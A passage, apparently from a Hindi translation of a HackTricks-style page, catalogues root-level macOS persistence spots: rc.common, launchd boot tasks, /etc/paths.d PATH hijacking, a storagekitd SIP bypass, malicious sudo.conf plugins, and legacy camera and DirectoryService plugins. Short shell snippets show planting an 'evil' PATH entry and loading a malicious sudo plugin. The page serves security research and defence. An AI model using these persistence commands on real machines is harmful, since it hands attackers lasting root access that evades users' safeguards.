> [!CAUTION] > **यह आधुनिक MacOS संस्करणों में काम नहीं करता**

यहाँ **ऐसे कमांड रखना भी संभव है जो स्टार्टअप पर निष्पादित होंगे।** सामान्य rc.common स्क्रिप्ट का उदाहरण:

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### <span class="translation-source-anchor" id="launchd-boot-tasks"></span>launchd बूट कार्य

विवरण: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- सैंडबॉक्स को बायपास करने के लिए उपयोगी: [🔴](https://emojipedia.org/large-red-circle) (रूट आवश्यक)
- रूट आवश्यक है, साथ ही पथ के अनुसार **SIP बायपास** या **`kTCCServiceSystemPolicySysAdminFiles`**/पूर्ण डिस्क एक्सेस अनुमति आवश्यक है

#### <span class="translation-source-anchor" id="location-41"></span>स्थान

`launchd` अपने **`__TEXT,__config`** अनुभाग में एक plist एम्बेड करता है, जिसमें शुरुआती "बूट कार्यों" का वर्णन होता है। इसमें कई संदर्भ स्क्रिप्ट/बाइनरी हैं जो डिफ़ॉल्ट रूप से **मौजूद नहीं** होतीं और जिन्हें कोई हमलावर बना सकता है:

- SIP-बायपास सेट: **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- TCC/FDA सेट: **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` केवल Sequoia+ पर पहले से मौजूद है)

#### <span class="translation-source-anchor" id="description--exploitation-27"></span>विवरण और शोषण

यह देखने के लिए एम्बेडेड टास्क टेबल डंप करें कि `launchd` कौन-सी फ़ाइलें चलाएगा और कौन-सी कुंजियाँ समर्थित हैं (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…):

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

संदर्भित फ़ाइलों में से एक (जैसे, `/etc/rc.server`) बनाने पर `launchd` अगले (यूज़रस्पेस) रीबूट पर उसे चलाएगा। सबसे उपयोगी प्रविष्टियाँ SIP द्वारा प्रतिबंधित हैं या इनके लिए TCC SysAdminFiles/Full Disk Access आवश्यक है, इसलिए यह रूट-स्तर की, रीबूट से सक्रिय होने वाली तकनीक है।<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

लेख: [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

`rc.trampoline` बूट टास्क, बूट के समय NVRAM वेरिएबल `apple-trusted-trampoline` में संग्रहीत **प्लैटफ़ॉर्म (Apple द्वारा हस्ताक्षरित) बाइनरी** चलाता है, लेकिन **केवल तभी, जब `rc.trampoline=1` बूट-आर्ग सेट हो और SIP अक्षम हो** (लगभग 390&nbsp;KB की आकार सीमा और ब्लॉकिंग/तेज़ी से लौटने की शर्त के साथ)। क्योंकि इसके लिए **रूट + SIP अक्षम होना + Apple द्वारा हस्ताक्षरित पेलोड** आवश्यक है, इसलिए वास्तविक दुनिया में पर्सिस्टेंस के लिए यह व्यावहारिक रूप से अनुपयोगी है और यहाँ केवल पूर्णता के लिए सूचीबद्ध है।<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/paths और /etc/paths.d (PATH हाइजैक)

- सैंडबॉक्स को बायपास करने में उपयोगी: [🔴](https://emojipedia.org/large-red-circle) (लिखने के लिए रूट आवश्यक)
- रूट आवश्यक

#### <span class="translation-source-anchor" id="location-42"></span>स्थान

- **`/etc/paths`** और **`/etc/paths.d/*`** — **`path_helper`** द्वारा पढ़े जाते हैं (जिसे `/etc/zprofile` से चलाया जाता है) ताकि लॉगिन के समय डिफ़ॉल्ट `PATH` बनाया जा सके।

#### <span class="translation-source-anchor" id="description--exploitation-28"></span>विवरण और शोषण

दोनों का स्वामित्व रूट के पास है। हमलावर के नियंत्रण वाली डायरेक्टरी को आगे जोड़ने से (`/etc/paths` संपादित करके या `/etc/paths.d/` में फ़ाइल डालकर) वह डायरेक्टरी हर नए लॉगिन शेल के `PATH` में शुरुआती स्थान पर दिखाई देती है, इसलिए किसी आम कमांड (`ls`, `git`, …) के नाम वाली दुर्भावनापूर्ण बाइनरी असली कमांड को **छिपाकर उसकी जगह ले लेती** है और पीड़ित के अगली बार उसे चलाने पर निष्पादित होती है।

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>storagekitd SIP बायपास (CVE-2024-44243)

लेख: [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- सैंडबॉक्स को बायपास करने में उपयोगी: [🔴](https://emojipedia.org/large-red-circle) (रूट आवश्यक)
- रूट आवश्यक; परिणामस्वरूप **SIP बायपास हो जाता है**। प्रभावित macOS संस्करण **15.0–15.1**, समाधान **15.2** में

#### <span class="translation-source-anchor" id="location-43"></span>स्थान

- फ़ाइल सिस्टम बंडल को **`/Library/Filesystems/`** में डालें।

#### <span class="translation-source-anchor" id="description--exploitation-29"></span>विवरण और शोषण

`storagekitd` के पास **`com.apple.rootless.install.heritable`** एंटाइटलमेंट है और इस SIP-बाइपास क्षमता वाले फ़ाइल सिस्टम बंडलों के बाइनरी को **विरासत में मिली** क्षमता के साथ शुरू करता है। दुर्भावनापूर्ण फ़ाइल सिस्टम बंडल डालकर, हमलावर SIP को बाइपास करके कोड चला सकता था और **स्थायी कर्नेल एक्सटेंशन** इंस्टॉल कर सकता था या SIP-सुरक्षित `LaunchDaemon` डायरेक्टरियों में लिख सकता था — ऐसी स्थायित्व व्यवस्था जो सामान्य सुरक्षा उपायों से बची रहती है और उन्हें निष्प्रभावी करती है।<sup>[[46]](#references)</sup> Apple ने macOS Sequoia 15.2 में इसे ठीक किया।

### <span class="translation-source-anchor" id="sudo-plugins-etcsudoconf"></span>sudo प्लग-इन (/etc/sudo.conf)

लेख: [sudo प्लग-इन लिखने पर (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- सैंडबॉक्स को बाइपास करने में उपयोगी: [🔴](https://emojipedia.org/large-red-circle) (`/etc/sudo.conf` में लिखने के लिए root आवश्यक है)
- इंस्टॉल करने के लिए root आवश्यक; इसके बाद प्लग-इन **हर `sudo` इनवोकेशन के भीतर** चलता है (setuid-root संदर्भ)

#### <span class="translation-source-anchor" id="location-44"></span>स्थान

- **`/etc/sudo.conf`** — `Plugin` पंक्तियाँ **`/usr/libexec/sudo/`** से (या किसी पूर्ण पथ से) साझा ऑब्जेक्ट लोड करती हैं। डिफ़ॉल्ट रूप से अनुपस्थित (sudo अंतर्निहित नीति का उपयोग करता है), इसलिए इसे बनाना एक साफ़ हुक है।

#### <span class="translation-source-anchor" id="description--exploitation-30"></span>विवरण और शोषण

`sudo` अपनी नीति/अनुमोदन/ऑडिट प्लग-इन `/etc/sudo.conf` से लोड करता है। क्योंकि `sudo` setuid-root है, इसलिए दुर्भावनापूर्ण साझा-ऑब्जेक्ट प्लग-इन हर बार किसी भी उपयोगकर्ता द्वारा `sudo` चलाए जाने पर **root विशेषाधिकारों के साथ** चलता है — यह टिकाऊ root स्थायित्व देता है और हर sudo कमांड को भी देखता है।<sup>[[51]](#references)</sup> macOS में sudo 1.9.x आता है, जो प्लग-इन API का समर्थन करता है।

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### <span class="translation-source-anchor" id="coremediaio-dal-plug-ins"></span>CoreMediaIO DAL प्लग-इन

लेख: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
न्यूनतम उदाहरण: [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **पुराना तंत्र:** macOS 12.3 से अप्रचलित। macOS 14.1 और उसके बाद के संस्करण पुराने वीडियो प्लग-इन को डिफ़ॉल्ट रूप से अक्षम रखते हैं। इस पथ के काम करने से पहले उपयोगकर्ता को Recovery से पुराना वीडियो समर्थन बहाल करना होगा; केवल लिखने योग्य डायरेक्टरी पर्याप्त नहीं है। [Apple के मौजूदा समर्थन निर्देश](https://support.apple.com/en-us/108387)।
- प्लग-इन डायरेक्टरी में लिखने के लिए root आवश्यक है। कोड निष्पादन ऐसे संगत क्लाइंट पर निर्भर करता है जो अब भी DAL प्लग-इन लोड करता हो; macOS 26 पर इसका रनटाइम परीक्षण नहीं किया गया।

#### <span class="translation-source-anchor" id="location-45"></span>स्थान

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - root आवश्यक
  - **ट्रिगर:** पुराना समर्थन बहाल किए जाने **के बाद** कोई संगत कैमरा क्लाइंट डिवाइसों की सूची बनाता है। क्लाइंट लाइब्रेरी सत्यापन किसी तृतीय-पक्ष प्लग-इन को रोक सकता है।

#### <span class="translation-source-anchor" id="description--exploitation-31"></span>विवरण और शोषण

CoreMediaIO **DAL** (डिवाइस एब्स्ट्रैक्शन लेयर) प्लग-इन कुछ कैमरा ऐप्लिकेशनों द्वारा उसी प्रक्रिया के भीतर लोड किए जाते थे। Apple का [कैमरा-एक्सटेंशन प्रस्तुतीकरण](https://developer.apple.com/videos/play/wwdc2022/10022/) स्पष्ट रूप से कहता है कि पुराने DAL प्लग-इन FaceTime, QuickTime Player या Photo Booth के साथ **काम नहीं** करते थे, और कई अन्य क्लाइंट लाइब्रेरी सत्यापन लागू करते हैं। आधुनिक [Core Media I/O एक्सटेंशन](https://developer.apple.com/documentation/coremediaio) अलग इंस्टॉलेशन और अनुमोदन मॉडल के साथ, प्रक्रिया से बाहर चलते हैं। प्रक्रिया के भीतर काम करने वाली ऐतिहासिक तकनीक से यह निष्कर्ष नहीं निकलता कि मौजूदा macOS पर Camera TCC को आम तौर पर बायपास किया जा सकता है।<sup>[[53]](#references)[[54]](#references)</sup>

macOS 26 पर केवल-पठन अवलोकन: `/Library/CoreMediaIO/Plug-Ins/DAL` मौजूद है और इसका स्वामित्व root के पास है। न तो पुराने समर्थन की पुष्टि की गई, न ही किसी क्लाइंट में लोड होने की।

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Directory Service प्लग-इन

विवरण: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **पुराना, सशर्त तंत्र:** इंस्टॉल करने के लिए root और वास्तव में कॉन्फ़िगर तथा लोड किया गया प्लग-इन आवश्यक है। DirectoryService का प्लग-इन API अप्रचलित है; इसे बूट ट्रिगर मानने से पहले लक्षित Mac का Open Directory कॉन्फ़िगरेशन देखें।

#### <span class="translation-source-anchor" id="location-46"></span>स्थान

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - root आवश्यक
  - **ट्रिगर:** जब Open Directory को आवश्यकता होती है, तब `dspluginhelperd` पात्र और कॉन्फ़िगर किए गए प्लग-इन को लोड करता है। [Apple की प्लग-इन रनटाइम मार्गदर्शिका](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) कहती है कि स्टार्टअप के लिए कॉन्फ़िगर नहीं किए गए प्लग-इन, उनका नोड खोले जाने पर देर से लोड हो सकते हैं।

#### <span class="translation-source-anchor" id="description--exploitation-32"></span>विवरण और शोषण

`dspluginhelperd` पुराने DirectoryService प्लग-इन बंडलों का समर्थन करता है। जहाँ पुराने प्लग-इन को स्वीकार और सक्रिय किया जाता है, वहाँ दुर्भावनापूर्ण प्लग-इन विशेषाधिकार-युक्त निष्पादन का रास्ता बन सकता है; यह PAM और Authorization Plugins से अलग है। डायरेक्टरी का मौजूद होना यह साबित नहीं करता कि नया लिखा गया प्लग-इन अगले बूट पर चलेगा। macOS 26.5 पर Apple के स्थानीय `dspluginhelperd(8)` और `opendirectoryd(8)` मैनुअल अब भी हेल्पर और इस पुराने रास्ते को सूचीबद्ध करते हैं।<sup>[[53]](#references)</sup>

macOS 26 पर केवल-पठन अवलोकन: `/Library/DirectoryServices/PlugIns` और `/usr/libexec/dspluginhelperd` मौजूद हैं। इस परीक्षण के दौरान कोई प्लग-इन इंस्टॉल, कॉन्फ़िगर या लोड नहीं किया गया।

## <span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>पर्सिस्टेंस तकनीकें और टूल

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [2025, इन्फोस्टीलर का साल](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [अच्छे पुराने LaunchAgents से आगे - 1 - शेल स्टार्टअप फ़ाइलें](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [अच्छे पुराने LaunchAgents से आगे - 18 - X11 और XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [अच्छे पुराने LaunchAgents से आगे - 21 - दोबारा खोले गए ऐप्लिकेशन](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [अच्छे पुराने LaunchAgents से आगे - 20 - Terminal की प्राथमिकताएँ](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [अच्छे पुराने LaunchAgents से आगे - 13 - ऑडियो प्लग-इन](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [ऑडियो यूनिट प्लग-इन (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [अच्छे पुराने LaunchAgents से आगे - 12 - QuickLook प्लग-इन](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [अच्छे पुराने LaunchAgents से आगे - 22 - LoginHook और LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [अच्छे पुराने LaunchAgents से आगे - 4 - cron जॉब](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [अच्छे पुराने LaunchAgents से आगे - 2 - iTerm2 स्टार्टअप](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [अच्छे पुराने LaunchAgents से आगे - 7 - xbar प्लग-इन](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [अच्छे पुराने LaunchAgents से आगे - 8 - Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [अच्छे पुराने LaunchAgents से आगे - 6 - SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [अच्छे पुराने LaunchAgents से आगे - 3 - लॉगिन आइटम](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [अच्छे पुराने LaunchAgents से आगे - 14 - atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [अच्छे पुराने LaunchAgents से आगे - 24 - फ़ोल्डर ऐक्शन](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [macOS पर स्थायित्व के लिए फ़ोल्डर ऐक्शन (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [अच्छे पुराने LaunchAgents से आगे - 27 - Dock शॉर्टकट](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [अच्छे पुराने LaunchAgents से आगे - 17 - रंग चयनकर्ता](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [अच्छे पुराने LaunchAgents से आगे - 26 - Finder Sync प्लग-इन](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] ["Mac File Opener" के स्थायित्व का विश्लेषण (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [अच्छे पुराने LaunchAgents से आगे - 16 - स्क्रीन सेवर](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [अपनी पहुँच बनाए रखना: macOS स्थायित्व के लिए स्क्रीनसेवर (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [अच्छे पुराने LaunchAgents से आगे - 11 - Spotlight इंपोर्टर](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [अच्छे पुराने LaunchAgents से आगे - 9 - प्रेफ़रेंस पेन](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [अच्छे पुराने LaunchAgents से आगे - 19 - आवधिक स्क्रिप्ट](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [अच्छे पुराने LaunchAgents से आगे - 5 - प्लगेबल ऑथेंटिकेशन मॉड्यूल (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [अच्छे पुराने LaunchAgents से आगे - 28 - प्राधिकरण प्लग-इन](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [प्राधिकरण प्लग-इन के ज़रिए स्थायी क्रेडेंशियल चोरी (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [पारंपरिक LaunchAgents से आगे - 30 - man कॉन्फ़िगरेशन फ़ाइल - man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [पारंपरिक LaunchAgents से आगे - 25 - Apache2 मॉड्यूल](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [पारंपरिक LaunchAgents से आगे - 31 - BSM ऑडिट फ़्रेमवर्क](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [पारंपरिक LaunchAgents से आगे - 23 - emond, इवेंट मॉनिटर डेमन](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [पारंपरिक LaunchAgents से आगे - 29 - amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [पारंपरिक LaunchAgents से आगे - 15 - xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [पारंपरिक LaunchAgents से आगे - 10 - एप्लिकेशन स्क्रिप्ट फ़ाइलें](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [पारंपरिक LaunchAgents से आगे - 32 - Dock टाइल प्लगइन्स](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [पारंपरिक LaunchAgents से आगे - 33 - विजेट](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [पारंपरिक LaunchAgents से आगे - 34 - launchd बूट कार्य](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [पारंपरिक LaunchAgents से आगे - 35 - NVRAM के माध्यम से बने रहना (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [OS X में बने रहने के लिए ईमेल का उपयोग (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Apple Mail नियम की संदिग्ध Plist संशोधन (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [दुर्भावनापूर्ण प्रोफ़ाइलें - Mac के लिए सबसे गंभीर खतरों में से एक (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [Mac Malware की कला खंड 1 - अध्याय 0x2: स्थायित्व (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [CVE-2024-44243 का विश्लेषण: कर्नेल एक्सटेंशन के ज़रिए macOS SIP को बायपास करना (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [Claude Code प्रोजेक्ट फ़ाइलों के ज़रिए RCE और API टोकन की चोरी (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [GitHub Copilot और Cursor में नई भेद्यता - नियम फ़ाइल का बैकडोर (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome - इंस्टॉल करने के वैकल्पिक तरीके (बाहरी एक्सटेंशन)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [Mac पर Chrome में ExtensionInstallForcelist हटाना (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [Sudo प्लगइन्स लिखने पर (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [कस्टम URL स्कीम के ज़रिए Mac पर दूरस्थ शोषण (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [प्लगइन्स का दुरुपयोग करने वाली macOS स्थायित्व की दो तरकीबें (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [CoreMediaIO DAL का न्यूनतम उदाहरण (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [स्प्लॉइटलाइट: स्पॉटलाइट-आधारित macOS TCC की एक भेद्यता का विश्लेषण (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Python `site` मॉड्यूल का दस्तावेज़ीकरण (.pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [स्पॉटलाइट से Apple Intelligence तक — macOS AI को शक्ति देने वाला डेटा चुराने के लिए 0day का दुरुपयोग](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — पैकेज स्टार्टअप कॉन्फ़िगरेशन फ़ाइलें](https://peps.python.org/pep-0829/)
- [59] [Python 3.15 `site` दस्तावेज़ीकरण — स्टार्टअप एंट्री पॉइंट](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829 और `.start` फ़ाइलें](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
